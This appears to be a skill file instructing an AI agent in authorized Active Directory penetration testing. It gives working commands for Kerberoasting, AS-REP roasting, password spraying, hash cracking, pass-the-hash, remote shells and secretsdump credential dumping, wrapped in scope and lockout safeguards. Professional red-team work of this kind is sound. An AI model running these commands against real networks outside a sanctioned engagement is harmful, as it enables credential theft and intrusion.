---
name: ad-attack
description: Use for authorized Active Directory / internal Windows engagements - enumeration, Kerberos abuse, ADCS, NTLM relay/coercion, BloodHound attack-path analysis, credential access and lateral movement with NetExec (nxc), bloodhound-python, impacket and evil-winrm. Always pair with scope-roe and engagement-notes.
---

# Active Directory Attack Methodology

Authorized internal engagements only. Load `scope-roe` first: confirm domain/DC scope, lockout threshold, prohibited actions (DoS, DA-level changes, persistence, coercion) and testing window. Log every command to `engagements/<slug>/log.md` and each validated path/credential reference to `creds.md` / `attack-graph.md`.

## Tooling on this WSL Kali box

```bash
export PATH="$HOME/.local/bin:$HOME/go/bin:$PATH"
# nxc (NetExec), bloodhound-python, kerbrute, evil-winrm, dnsx, nmap, impacket scripts:
# GetNPUsers.py, GetUserSPNs.py, secretsdump.py, psexec.py, wmiexec.py, smbclient.py,
# ntlmrelayx.py, rpcdump.py, samrdump.py, asmbclient (all from venv via tools/bin symlinks)
```

Optional add-ons (user-space):
- certipy (ADCS): `python3 -m pip install certipy-ad` → `tools/venv/bin/certipy`
- Responder: `git clone https://github.com/lgandx/Responder ~/tools/Responder`
- Ligolo-ng for pivoting (see `network-pivot` skill)

## Safety gates (do not skip)

- **Lockout**: check policy before any spray/auth attempt (`nxc smb <DC> -u user -p pass --pass-pol`). Never exceed half the lockout threshold in a window.
- **No DA/domain-wide destructive changes, no DCsync of production unless explicitly in RoE, no persistence unless permitted in writing.**
- **NTLM relay / coercion / poisoning are high-impact**: only with explicit RoE permission, and never against the DC or critical servers unless approved.
- Prefer read-only enumeration first; prove paths with minimum noise; record every credential/access.

## Phase 1 — Discovery (unauthenticated)

```bash
# DC / domain discovery
nmap -Pn -p 53,88,135,139,389,445,464,636,3268,3269,5985,9389 <subnet>
nxc smb <DC_IP>
nxc smb <subnet> -u '' -p ''        # null sessions / guest, SMB signing
nxc ldap <DC_IP> -u '' -p ''        # anonymous LDAP if allowed
dnsx -d <domain> -r <DC_IP>
dig @<DC_IP> _ldap._tcp.dc._msdcs.<domain> SRV
```

Record in `state.md`: DC host/IP, domain name, SMB signing status, OS versions.

## Phase 2 — Username discovery & pre-auth enumeration

```bash
# Username enumeration via kerbrute (low noise per username; respect lockout rules)
kerbrute userenum -d <domain> --dc <DC_IP> users.txt

# RID cycling via nxc (uses built-in RID brute; read-only but moderate noise)
nxc smb <DC_IP> -u <user> -p <pass> --rid-brute
```

## Phase 3 — Authenticated enumeration

```bash
# Domain users/groups/shares/loggedon sessions/password policy
nxc smb <DC_IP> -u <user> -p <pass> --users --groups --shares --loggedon-users --pass-pol
nxc ldap <DC_IP> -u <user> -p <pass> --users --groups --computers
nxc smb <target> -u <user> -p <pass> --shares
nxc ldap <DC_IP> -u <user> -p <pass> --find-object 'sAMAccountName=*' # or ldapsearch

# BloodHound collection (all collectors; safe read-only LDAP queries)
bloodhound-python -u <user> -p <pass> -d <domain> -ns <DC_IP> -c all --zip
# output zip -> import into BloodHound (analyze own path, never modify graph)
```

Key ADCS check (if certipy installed):

```bash
certipy find -u <user>@<domain> -p <pass> -dc-ip <DC_IP> -stdout
# Identify vulnerable templates: ESC1-ESC8; only exploit with approved scope.
```

Record hosts with `unconstrained delegation`, `constrained delegation`, `adminCount=1`, GPOs, SQL/Web servers, and user sessions in `attack-graph.md`.

## Phase 4 — Kerberos & credential attacks

```bash
# AS-REP roasting (users with DONT_REQ_PREAUTH)
GetNPUsers.py <domain>/ -dc-ip <DC_IP> -usersfile users.txt -no-pass -format hashcat

# Kerberoasting (request SPN tickets for offline cracking)
GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile kerb.txt

# Password spraying — respect lockout! One password, many users, pause per threshold
nxc smb <DC_IP> -u users.txt -p '<Season><Year>!' --continue-on-success
```

Cracking (authorized scope only; hashes stay inside engagement folder):

```bash
hashcat -m 18200 kerb.txt /usr/share/wordlists/rockyou.txt   # Kerberoast
hashcat -m 13100 asrep.txt /usr/share/wordlists/rockyou.txt   # AS-REP
```

## Phase 5 — Lateral movement & access validation

```bash
# Test credential validity + local admin on hosts (read-only checks)
nxc smb <subnet> -u <user> -p <pass>
nxc winrm <subnet> -u <user> -p <pass>
nxc ldap <DC_IP> -u <user> -p <pass>

# Shell access only where authorized / in scope
evil-winrm -i <host> -u <user> -p <pass>
nxc winrm <host> -u <user> -p '<pass>' -x 'whoami /all'

# Pass-the-Hash (if hash available and scope allows)
nxc smb <host> -u <user> -H <NTLM_hash>
nxc winrm <host> -u <user> -H <NTLM_hash> -x 'whoami'

# Impacket alternatives
secretsdump.py <domain>/<user>:<pass>@<host> -just-dc-user <user> # only if RoE allows
psexec.py <domain>/<user>:<pass>@<host>
wmiexec.py <domain>/<user>:<pass>@<host>
```

## Phase 6 — High-impact paths (explicit RoE confirmation required)

- **NTLM relay / coercion** (Responder + ntlmrelayx, PetitPotam/EFSRPC coercion): only with written approval; never against DC unless explicitly scoped.
- **ADCS exploitation** (ESC1/ESC2/ESC8 etc. via certipy): validate template conditions first, request certificate only within scope, record issued cert/principal.
- **ACL abuse / delegation** from BloodHound paths (GenericAll, WriteDacl, ForceChangePassword, AllowedToAct, RBCD): apply minimum change, record before/after, plan cleanup.
- **DPAPI / GMSA / LAPS / SCCM / MSSQL** paths: follow BloodHound evidence, prefer read-only proof.
- **Pivot into internal network** via `network-pivot` skill; keep tunnel actions logged.

## Phase 7 — Evidence & handoff

- Write each valid path to `findings.md` as `candidate` with MITRE ATT&CK IDs (T1078, T1110, T1558.003, T1558.004, T1649, T1550.002, T1021.002, T1021.006, T1210...).
- Store command output in `evidence/ad/`, redact hashes/secrets (vault reference only).
- Report to `exploit-validator` for reproduction; only verified findings go into the report.
- Cleanup: remove any tools/scripts dropped on hosts if RoE requires; note in log.
